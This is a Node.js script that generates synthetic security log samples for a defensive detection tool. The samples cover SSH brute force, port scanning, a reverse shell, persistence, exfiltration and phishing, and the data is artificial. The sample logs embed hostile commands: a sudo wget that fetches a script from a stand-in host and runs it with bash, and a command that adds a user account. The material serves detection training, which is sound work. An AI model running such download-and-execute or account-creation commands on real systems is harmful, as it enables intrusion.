#!/usr/bin/env node
/**
 * Blue Team Sentinel — deterministic sample-data generator
 * SPDX-License-Identifier: MIT
 * Regenerates the synthetic datasets in app/samples/. All timestamps are
 * pinned to 2026-03-14 UTC so tests, books, and tutorials stay reproducible.
 * Run: node scripts/generate-samples.mjs
 */
import { mkdirSync, writeFileSync, readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';

const outDir = join(dirname(fileURLToPath(import.meta.url)), '..', 'samples');
mkdirSync(outDir, { recursive: true });

const pad = (n) => String(n).padStart(2, '0');
const ts = (h, m, s) => `2026-03-14T${pad(h)}:${pad(m)}:${pad(s)}.000Z`;
const iso = (t) => t.toISOString().replace(/\.\d{3}Z$/, '.000Z');

/* ---------------- brutus-auth.log : SSH brute force then success ---------------- */
{
  const users = ['admin', 'test', 'oracle', 'postgres', 'ubuntu', 'deploy', 'guest', 'oracle', 'admin1', 'root123'];
  const lines = [];
  let m = 41, s = 0;
  const at = (sec) => iso(new Date(Date.UTC(2026, 2, 14, 9, 0, sec)));
  const at2 = (sec) => new Date(Date.UTC(2026, 2, 14, 9, 0, sec));
  void at2;
  let t = 0;
  for (let i = 0; i < 26; i += 1) {
    t += 7 + (i % 5);
    m = Math.floor(t / 60);
    s = t % 60;
    const user = users[i % users.length];
    lines.push(`Mar 14 ${pad(9)}:${pad(m)}:${pad(s)} sentinel-web-01 sshd[${2000 + i}]: Failed password for invalid user ${user} from 65.2.161.68 port ${44210 + i} ssh2`);
    if (i % 3 === 0) {
      lines.push(`Mar 14 ${pad(9)}:${pad(m)}:${pad(s)} sentinel-web-01 sshd[${2000 + i}]: Invalid user ${user} from 65.2.161.68 port ${44210 + i}`);
    }
  }
  for (let i = 0; i < 8; i += 1) {
    t += 9;
    m = Math.floor(t / 60); s = t % 60;
    lines.push(`Mar 14 ${pad(9)}:${pad(m)}:${pad(s)} sentinel-web-01 systemd-logind[812]: New session 10${i} of user deploy.`);
  }
  t += 11; m = Math.floor(t / 60); s = t % 60;
  lines.push(`Mar 14 ${pad(9)}:${pad(m)}:${pad(s)} sentinel-web-01 sshd[2340]: Accepted password for deploy from 65.2.161.68 port 44298 ssh2`);
  lines.push(`Mar 14 ${pad(9)}:${pad(m)}:${pad(Number(s) + 1)} sentinel-web-01 sshd[2340]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)`);
  t += 30; m = Math.floor(t / 60); s = t % 60;
  lines.push(`Mar 14 ${pad(9)}:${pad(m)}:${pad(s)} sentinel-web-01 sudo: deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/wget http://cdn-updates.example/s.sh -O /tmp/s.sh`);
  lines.push(`Mar 14 ${pad(9)}:${pad(m)}:${pad(Number(s) + 2)} sentinel-web-01 sudo: deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash /tmp/s.sh`);
  writeFileSync(join(outDir, 'brutus-auth.log'), `${lines.join('\n')}\n`);
}

/* ------------- webshell-portscan.jsonl : internal sweep then reverse shell ------------- */
{
  const rows = [];
  let sec = 0;
  const ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 995, 1433, 1521, 2049, 3306, 3389, 5432, 5900, 6379, 8000, 8080, 8443, 9200, 27017, 11211, 4444, 5000];
  for (const p of ports) {
    sec += 2;
    rows.push({
      ts: ts(13, Math.floor(sec / 60), sec % 60),
      uid: `WQf Internal ${sec}`,
      src: '10.251.96.4', sport: 51000 + p,
      dst: '10.251.96.5', dport: p,
      proto: 'tcp', event: 'conn',
      bytes_out: 60, bytes_in: 0, duration: 0
    });
  }
  sec += 45;
  rows.push({
    ts: ts(13, Math.floor(sec / 60), sec % 60),
    uid: 'WQf reverse1', src: '10.251.96.5', sport: 49158,
    dst: '10.251.96.4', dport: 4444,
    proto: 'tcp', event: 'conn',
    bytes_out: 812, bytes_in: 14910, duration: 240
  });
  writeFileSync(join(outDir, 'webshell-portscan.jsonl'), rows.map((r) => JSON.stringify(r)).join('\n') + '\n');
}

/* ------------- unit42-sysmon.jsonl : backdoored remote-access tool persistence ------------- */
{
  const events = [
    { EventID: 1, TimeCreated: ts(10, 2, 11), Channel: 'Microsoft-Windows-Sysmon/Operational', Provider: 'Microsoft-Windows-Sysmon', Computer: 'FIN-WKS-12.corp.example', EventData: { Image: 'C:\\Users\\public\\uvnc_helper.exe', CommandLine: '"C:\\Users\\public\\uvnc_helper.exe" -listen 5901 -autoreconnect', ParentImage: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE', User: 'CORP\\jmallory', Hashes: 'SHA256=9f2c0a4f1f4b39c5d69ee7d1df8db6b6a10b40fa3b3d5d3511ee4fa0f6c5a2c1' } },
    { EventID: 3, TimeCreated: ts(10, 2, 14), Channel: 'Microsoft-Windows-Sysmon/Operational', Provider: 'Microsoft-Windows-Sysmon', Computer: 'FIN-WKS-12.corp.example', EventData: { Image: 'C:\\Users\\public\\uvnc_helper.exe', DestinationIp: '198.51.100.23', DestinationPort: 443, Initiated: 'true', Protocol: 'tcp' } },
    { EventID: 11, TimeCreated: ts(10, 2, 12), Channel: 'Microsoft-Windows-Sysmon/Operational', Provider: 'Microsoft-Windows-Sysmon', Computer: 'FIN-WKS-12.corp.example', EventData: { Image: 'C:\\Users\\public\\uvnc_helper.exe', TargetFilename: 'C:\\Users\\public\\logs\\uvnc.log' } },
    { EventID: 13, TimeCreated: ts(10, 3, 2), Channel: 'Microsoft-Windows-Sysmon/Operational', Provider: 'Microsoft-Windows-Sysmon', Computer: 'FIN-WKS-12.corp.example', EventData: { EventType: 'SetValue', TargetObject: 'HKU\\S-1-5-21-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\UvncHelper', Details: 'C:\\Users\\public\\uvnc_helper.exe' } },
    { EventID: 7045, TimeCreated: ts(10, 4, 47), Channel: 'System', Provider: 'Service Control Manager', Computer: 'FIN-WKS-12.corp.example', EventData: { ServiceName: 'UvncHelperSvc', FileName: 'C:\\Users\\public\\uvnc_helper.exe', ServiceType: 'own process', StartMode: 'auto start', AccountName: 'LocalSystem' } },
    { EventID: 1, TimeCreated: ts(10, 5, 3), Channel: 'Microsoft-Windows-Sysmon/Operational', Provider: 'Microsoft-Windows-Sysmon', Computer: 'FIN-WKS-12.corp.example', EventData: { Image: 'C:\\Windows\\System32\\cmd.exe', CommandLine: 'cmd.exe /c net user support_ops /add', ParentImage: 'C:\\Users\\public\\uvnc_helper.exe', User: 'CORP\\jmallory' } }
  ];
  writeFileSync(join(outDir, 'unit42-sysmon.jsonl'), events.map((e) => JSON.stringify(e)).join('\n') + '\n');
}

/* ------------- telly-exfil.jsonl : beaconing + staged outbound transfers ------------- */
{
  const rows = [];
  const start = Date.UTC(2026, 2, 14, 21, 5, 0);
  for (let i = 0; i < 30; i += 1) {
    const t = new Date(start + i * 60000);
    rows.push({
      ts: iso(t),
      uid: `EXF bcn ${i}`,
      src: '10.40.7.15', sport: 49500 + i,
      dst: '203.0.113.90', dport: 443,
      proto: 'tcp', event: 'conn',
      bytes_out: 2400000 + (i % 5) * 410000,
      bytes_in: 420 + i,
      duration: 3
    });
  }
  writeFileSync(join(outDir, 'telly-exfil.jsonl'), rows.map((r) => JSON.stringify(r)).join('\n') + '\n');
}

/* ------------- phishing-netflix.eml : brand impersonation, SPF passes on attacker domain ------------- */
{
  const eml = [
    'Received: from mail-phishexample-net (mail.phishexample.net [198.51.100.77])',
    '        by mx.corp.example (Postfix) with ESMTPS id 4A1B2C3D4E',
    '        for <accounts@corp.example>; Sat, 14 Mar 2026 08:15:22 +0000 (UTC)',
    'Authentication-Results: mx.corp.example; spf=pass smtp.mailfrom=phishexample.net; dkim=pass header.d=phishexample.net; dmarc=none action=none header.from=phishexample.net',
    'From: "Netflix Member Services" <billing@phishexample.net>',
    'Reply-To: runpayments@fastmail-cache.example',
    'Return-Path: <bounce@phishexample.net>',
    'To: accounts@corp.example',
    'Subject: [Action Required] Your last payment failed - membership on hold',
    'Date: Sat, 14 Mar 2026 08:15:20 +0000',
    'MIME-Version: 1.0',
    'Content-Type: multipart/mixed; boundary="K3TCHUP-MIX-001"',
    '',
    '--K3TCHUP-MIX-001',
    'Content-Type: text/plain; charset=utf-8',
    '',
    'Your payment method was declined and your membership is on hold.',
    'Update your billing details within 24 hours to keep watching.',
    '',
    '--K3TCHUP-MIX-001',
    'Content-Type: application/octet-stream; name="Invoice_2026_03.pdf.bin"',
    'Content-Disposition: attachment; filename="Invoice_2026_03.pdf.bin"',
    '',
    'UEsDBBQAAAgAAM Synthetic attachment placeholder bytes for the training sample.',
    '--K3TCHUP-MIX-001--',
    ''
  ];
  writeFileSync(join(outDir, 'phishing-netflix.eml'), eml.join('\n'));
}

const demoSamples = join(dirname(fileURLToPath(import.meta.url)), '..', 'demo-public', 'samples');
mkdirSync(demoSamples, { recursive: true });
for (const f of ['brutus-auth.log', 'webshell-portscan.jsonl', 'unit42-sysmon.jsonl', 'telly-exfil.jsonl', 'phishing-netflix.eml']) {
  writeFileSync(join(demoSamples, f), readFileSync(join(outDir, f)));
}

console.log('samples written to', outDir);
